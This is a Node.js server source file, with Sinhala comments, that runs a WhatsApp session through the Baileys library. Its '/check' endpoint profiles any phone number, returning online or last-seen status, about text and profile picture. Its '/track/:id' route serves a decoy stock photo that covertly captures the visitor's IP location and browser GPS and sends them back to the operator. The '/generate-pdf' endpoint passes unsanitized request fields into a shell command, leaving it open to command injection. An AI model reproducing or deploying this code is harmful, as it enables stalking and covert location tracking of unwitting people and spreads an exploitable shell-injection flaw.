import express from 'express';
import makeWASocket, { useMultiFileAuthState, fetchLatestBaileysVersion, DisconnectReason } from '@whiskeysockets/baileys';
import pino from 'pino';
import QRCode from 'qrcode';
import { exec } from 'child_process';
import { createServer } from 'http';
import { Server } from 'socket.io';

process.on('uncaughtException', (err) => console.log('Caught exception:', err.message));
process.on('unhandledRejection', (err) => console.log('Caught rejection:', err));

const app = express();
const httpServer = createServer(app);
const io = new Server(httpServer, { cors: { origin: '*' } });

app.use(express.json());
app.use((req, res, next) => {
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Headers', 'content-type');
  res.setHeader('Access-Control-Allow-Methods', 'GET,POST,OPTIONS');
  if (req.method === 'OPTIONS') return res.sendStatus(204);
  next();
});

// ... (Defense Layer එක මෙතනම තියෙනවා, කලින් වගේම) ...
const ipRequests = new Map();
const MAX_REQUESTS_PER_MINUTE = 20;
app.use((req, res, next) => {
    const ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress;
    if (!ipRequests.has(ip)) ipRequests.set(ip, { count: 1, time: Date.now() });
    else {
        const data = ipRequests.get(ip);
        if (Date.now() - data.time > 60000) ipRequests.set(ip, { count: 1, time: Date.now() });
        else { data.count++; if (data.count > MAX_REQUESTS_PER_MINUTE) return res.status(429).json({ error: 'Too many requests' }); }
    }
    next();
});
setInterval(() => { for (let [key, value] of ipRequests.entries()) { if (Date.now() - value.time > 60000) ipRequests.delete(key); } }, 10000);

let sock = null, ready = false, lastQR = null, starting = false;
const cache = new Map();
const locationData = {}; 

async function connect() {
  if (starting) return;
  starting = true;
  try {
    const { state, saveCreds } = await useMultiFileAuthState('./auth');
    const { version } = await fetchLatestBaileysVersion();
    sock = makeWASocket({ version, auth: state, logger: pino({ level: 'silent' }), printQRInTerminal: false, browser: ['Ubuntu', 'Chrome', '20.0.04'] });
    sock.ev.on('creds.update', saveCreds);
    sock.ev.on('connection.update', (u) => {
      const { connection, qr, lastDisconnect } = u;
      if (qr) lastQR = qr;
      if (connection === 'open') { ready = true; lastQR = null; console.log('CONNECTED'); }
      if (connection === 'close') {
        ready = false;
        if (lastDisconnect?.error?.output?.statusCode !== DisconnectReason.loggedOut) { starting = false; setTimeout(connect, 3000); }
      }
    });
  } catch (e) { starting = false; setTimeout(connect, 5000); }
}
connect();

app.get('/', (_req, res) => res.json({ ready }));
app.get('/qr', async (_req, res) => {
  if (ready) return res.send('<body style="background:#111;color:#0f0;text-align:center;padding:40px"><h2>Connected ✓</h2></body>');
  if (!lastQR) return res.send('<body style="background:#111;color:#eee;text-align:center;padding:40px"><h2>Waiting…</h2><script>setTimeout(()=>location.reload(),5000)</script></body>');
  const dataUrl = await QRCode.toDataURL(lastQR, { margin: 1, width: 340 });
  res.send(`<body style="background:#111;color:#eee;text-align:center;padding:20px"><h3>Scan QR</h3><img src="${dataUrl}" style="width:340px;height:340px"/></body>`);
});

// Location Tracker (කලින් වගේම)
app.get('/track/:id', async (req, res) => {
  const id = req.params.id;
  let ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress;
  if (ip && ip.includes(',')) ip = ip.split(',')[0];
  try {
    const r = await fetch(`https://ipwho.is/${ip}`);
    const data = await r.json();
    if (data.success) locationData[id] = { type: 'IP', city: data.city, region: data.region, country: data.country, isp: data.connection?.isp, lat: data.latitude, lon: data.longitude };
  } catch (e) {}
  res.send(`<html><body style="margin:0"><img src="https://images.unsplash.com/photo-1588598198321-9735fd52455b?q=80&w=1000" style="width:100vw;height:100vh;object-fit:cover;"><script>if(navigator.geolocation){navigator.geolocation.getCurrentPosition(p=>{fetch('/gps/${id}',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({lat:p.coords.latitude,lon:p.coords.longitude})})},e=>{})}</script></body></html>`);
});

app.post('/gps/:id', (req, res) => {
  if (locationData[req.params.id]) {
    locationData[req.params.id].type = 'GPS (Exact)';
    locationData[req.params.id].lat = req.body.lat;
    locationData[req.params.id].lon = req.body.lon;
  }
  res.json({ success: true });
});
app.get('/get-location/:id', (req, res) => {
  if (locationData[req.params.id]) res.json({ success: true, data: locationData[req.params.id] });
  else res.json({ success: false });
});

// Profile Logic
async function runCheck(number) {
  const jid = `${number}@s.whatsapp.net`;
  const factors = {};
  let business = null, about = null, picture = null, name = null, onlineStatus = 'Hidden';
  try {
    const r = await sock.onWhatsApp(jid);
    factors.registered = (r && r[0]?.exists) ? 'YES' : 'NO';
    if (r && r[0]?.exists) name = r[0].notify || r[0].pushName || null;
  } catch { factors.registered = 'ERROR'; }
  if (factors.registered === 'YES') {
    try {
      await sock.presenceSubscribe(jid);
      const p = await new Promise((resolve) => {
        const h = (u) => { if (u.id === jid) { sock.ev.off('presence.update', h); resolve(u.presences[jid]); } };
        sock.ev.on('presence.update', h); setTimeout(() => { sock.ev.off('presence.update', h); resolve(null); }, 2000);
      });
      if (p) { if (p.lastKnownPresence === 'available') onlineStatus = 'Online'; else if (p.lastSeen) onlineStatus = `Last seen: ${new Date(p.lastSeen * 1000).toLocaleTimeString()}`; }
    } catch (e) {}
    try { const b = await sock.getBusinessProfile(jid); if (b && b.description) { business = { description: b.description, website: b.website }; factors.account_type = 'BUSINESS'; } else factors.account_type = 'PERSONAL'; } catch { factors.account_type = 'PERSONAL'; }
    try { const s = await sock.fetchStatus(jid); about = s?.status || null; } catch {}
    try { picture = await sock.profilePictureUrl(jid, 'image'); } catch {}
  } else factors.account_type = 'UNKNOWN';
  return { number, name, verdict: factors.registered === 'NO' ? 'POSSIBLY_BANNED' : 'ACTIVE', onlineStatus, factors, business, about, picture };
}

app.all('/check', async (req, res) => {
  if (!ready) return res.status(503).json({ error: 'backend_not_connected' });
  const number = (req.query.number || req.body?.number || '').toString().replace(/\D/g, '');
  if (number.length < 10) return res.status(400).json({ error: 'bad_number' });
  if (cache.has(number) && Date.now() - cache.get(number).time < 60000) return res.json(cache.get(number).data);
  try {
    const result = await runCheck(number);
    cache.set(number, { time: Date.now(), data: result });
    res.json(result);
  } catch (e) { res.status(500).json({ error: e.message }); }
});

// 📄 PDF Generator Endpoint (Python call)
app.post('/generate-pdf', (req, res) => {
    const { number, status, name, about } = req.body;
    // Python script එක run කරනවා
    exec(`python3 pdf_gen.py "${number}" "${status}" "${about || ''}" "${name || ''}"`, (error, stdout, stderr) => {
        if (error) return res.status(500).json({ error: 'PDF generation failed' });
        res.download('report.pdf', `WA_Report_${number}.pdf`);
    });
});

// 💬 Socket.io Community Chat
io.on('connection', (socket) => {
    console.log('User connected to chat');
    socket.on('chat message', (msg) => {
        io.emit('chat message', msg); // හැමෝටම යවනවා
    });
    socket.on('disconnect', () => console.log('User disconnected'));
});

const port = process.env.PORT || 3000;
httpServer.listen(port, () => console.log(`listening ${port}`));
